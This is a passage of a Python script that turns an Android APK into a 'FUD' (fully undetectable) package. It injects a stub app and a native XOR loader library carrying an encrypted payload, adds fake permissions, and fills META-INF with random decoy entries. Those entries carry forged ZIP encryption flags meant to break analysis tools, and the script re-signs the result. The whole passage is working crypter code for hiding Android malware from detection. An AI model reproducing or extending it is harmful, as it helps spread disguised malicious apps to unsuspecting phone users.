    idx = text.find("<application")
    text = text[:idx] + "\n".join(add_lines) + "\n    " + text[idx:]
    open(manifest_path, "w", encoding="utf-8").write(text)
    log(f"Manifest: StubApp + 5 asal ({len(missing)} jode) + {len(bloat_lines)} fake bloat")

    # --- rebuild ---
    log("Step 5: apktool b rebuild...")
    unsigned = os.path.join(workdir, "native_template_unsigned.apk")
    aapt_path = shutil.which("aapt2")
    _cmd = f'apktool b --aapt {aapt_path} --no-crunch "{dec}" -o "{unsigned}"' if aapt_path else f'apktool b --no-crunch "{dec}" -o "{unsigned}"'
    run(_cmd, fatal=True)

    # --- junk + flags + native lib ---
    log("Step 6: META-INF junk (stored+flagged) + native lib add...")
    junk_unsigned = os.path.join(workdir, "native_template_junk_unsigned.apk")
    fake_names = ["AndroidManifest.xml", "AndroidManifest.png", "AndroidManifest.9.png", "AndroidManifest.jpg",
                  "classes.dex.xml", "classes.dex.png", "classes.dex.9.png", "classes.dex.jpg",
                  "resources.arsc.xml", "resources.arsc.png", "resources.arsc.9.png",
                  " .xml", " .png", "  .xml", "  .png", "...xml", "...png", "...9.png", "...jpg"]
    bases = ["kotlin", "kotlin/reflect", "META-INF", "classes.dex", "AndroidManifest.xml", "resources.arsc"] if do_junk else []
    junk = set()
    so_bytes = open(so64, "rb").read()
    with zipfile.ZipFile(unsigned, "r") as zin, zipfile.ZipFile(junk_unsigned, "w", zipfile.ZIP_DEFLATED) as zout:
        existing = {i.filename for i in zin.infolist()}
        for info in zin.infolist():
            if info.is_dir():
                continue
            data = zin.read(info.filename)
            zi = zipfile.ZipInfo(info.filename)
            if info.filename == "AndroidManifest.xml":
                zi.compress_type = zipfile.ZIP_DEFLATED
            elif info.compress_type == zipfile.ZIP_STORED:
                zi.compress_type = zipfile.ZIP_STORED
                zi.extra = aligned_extra(zout, info.filename)
            else:
                zi.compress_type = zipfile.ZIP_DEFLATED
            zout.writestr(zi, data)
        # native lib (stored, 4096 aligned)
        libname = "lib/arm64-v8a/libfudloader.so"
        if libname not in existing:
            zi = zipfile.ZipInfo(libname)
            zi.compress_type = zipfile.ZIP_STORED
            zi.extra = aligned_extra(zout, libname, 4096)
            zout.writestr(zi, so_bytes)
        for base in bases:
            for fn in fake_names:
                name = f"{base}/{fn}"
                if name in existing or name in junk:
                    continue
                junk.add(name)
                zout.writestr(name, os.urandom(random.randint(50, 230)), compress_type=zipfile.ZIP_STORED)
        for d in (["maps", "keep", "checks", "services", "proguard", "notice", "versions", "licenses"] if do_junk else []):
            for _ in range(4):
                name = f"META-INF/{d}/{rnd(8)}.bin"
                junk.add(name)
                zout.writestr(name, os.urandom(random.randint(50, 230)), compress_type=zipfile.ZIP_STORED)
    with open(junk_unsigned, "r+b") as fh:
        data = bytearray(fh.read())
        with zipfile.ZipFile(junk_unsigned, "r") as z:
            for info in z.infolist():
                if info.filename in junk:
                    off = info.header_offset + 6
                    flag = data[off] | (data[off+1] << 8)
                    data[off] = (flag | 1) & 0xFF; data[off+1] = ((flag | 1) >> 8) & 0xFF
        eocd = data.rfind(b'PK\x05\x06')
        if eocd >= 0:
            cd_off = struct.unpack_from("<I", data, eocd + 16)[0]
            cd_count = struct.unpack_from("<H", data, eocd + 10)[0]
            p = cd_off
            for _ in range(cd_count):
                if data[p:p+4] != b'PK\x01\x02':
                    break
                flag_off = p + 8
                nlen, elen, clen = struct.unpack_from("<HHH", data, p + 28)
                name = data[p+46:p+46+nlen].decode(errors="ignore")
                if name in junk:
                    flag = data[flag_off] | (data[flag_off+1] << 8)
                    data[flag_off] = (flag | 1) & 0xFF; data[flag_off+1] = ((flag | 1) >> 8) & 0xFF
                p += 46 + nlen + elen + clen
        fh.seek(0); fh.write(data); fh.truncate()
    log(f"Junk lagaya: {len(junk)} entries (stored + flagged), native lib add")

    # --- sign stable ---
    log("Step 7: Stable keystore se sign (v2/v3)...")
    stable_ks = os.environ.get("FUD_KEYSTORE", "/data/user/0/ai.antigem/files/usr/tmp/fud_debug.keystore")
    ks = stable_ks if os.path.exists(stable_ks) else os.path.join(workdir, "debug.keystore")
    if not os.path.exists(ks):
        run(f'keytool -genkeypair -keystore "{ks}" -alias fud -keyalg RSA -keysize 2048 -validity 10000 -storepass 123456 -keypass 123456 -dname "CN=Android Debug, OU=Test, O=Test, L=Test, S=Test, C=US" -storetype PKCS12', fatal=True)
        try:
            os.makedirs(os.path.dirname(stable_ks), exist_ok=True)
            shutil.copy2(ks, stable_ks); ks = stable_ks
        except Exception:
            pass
    if os.path.exists(out_apk):
        os.remove(out_apk)
    run(f'apksigner sign --ks "{ks}" --ks-key-alias fud --ks-pass pass:123456 --key-pass pass:123456 --out "{out_apk}" "{junk_unsigned}"', fatal=True)
    r = run(f'apksigner verify --verbose "{out_apk}"')
    log(f"Verify:\n{r.stdout[:700]}", "*")
    # Auto-clean: decoded bada kachra hata do (final APK mehfooz rahega)
    try:
        shutil.rmtree(dec, ignore_errors=True)
        for _p in [unsigned, junk_unsigned]:
            try:
                if os.path.exists(_p) and os.path.abspath(_p) != os.path.abspath(out_apk):
                    os.remove(_p)
            except Exception:
                pass
    except Exception:
        pass
    log(f"Done -> {out_apk} ({os.path.getsize(out_apk)/1048576:.2f} MB)", "+")

if __name__ == "__main__":
    ap = __import__("argparse").ArgumentParser(description="Free native template converter (stub + native XOR loader + encrypted raw payload)")
    ap.add_argument("target", help="Target APK (jisko native template banana hai)")
    ap.add_argument("-o", "--out", default="free_native_template.apk", help="Output APK")
    ap.add_argument("-w", "--workdir", default="/tmp/free_native_work", help="Work dir")
    ap.add_argument("--bloat", dest="bloat", action="store_true", default=False, help="Fake permission bloat ON karo (default OFF — N1 wala chalnewala setting)")
    ap.add_argument("--no-bloat", dest="bloat", action="store_false", help="Fake permission bloat OFF (default)")
    ap.add_argument("--no-junk", action="store_true", help="META-INF junk + zip flag OFF")
    ap.add_argument("--app-name", default="", help="Custom app display naam (empty = original)")
    ap.add_argument("--logo", default="", help="Custom logo image path (PNG/JPG)")
    a = ap.parse_args()
    random.seed(__import__("time").time_ns())
    build(a.target, a.out, a.workdir, do_bloat=a.bloat, do_junk=not a.no_junk, app_name=a.app_name.strip() or None, logo_path=a.logo.strip() or None)
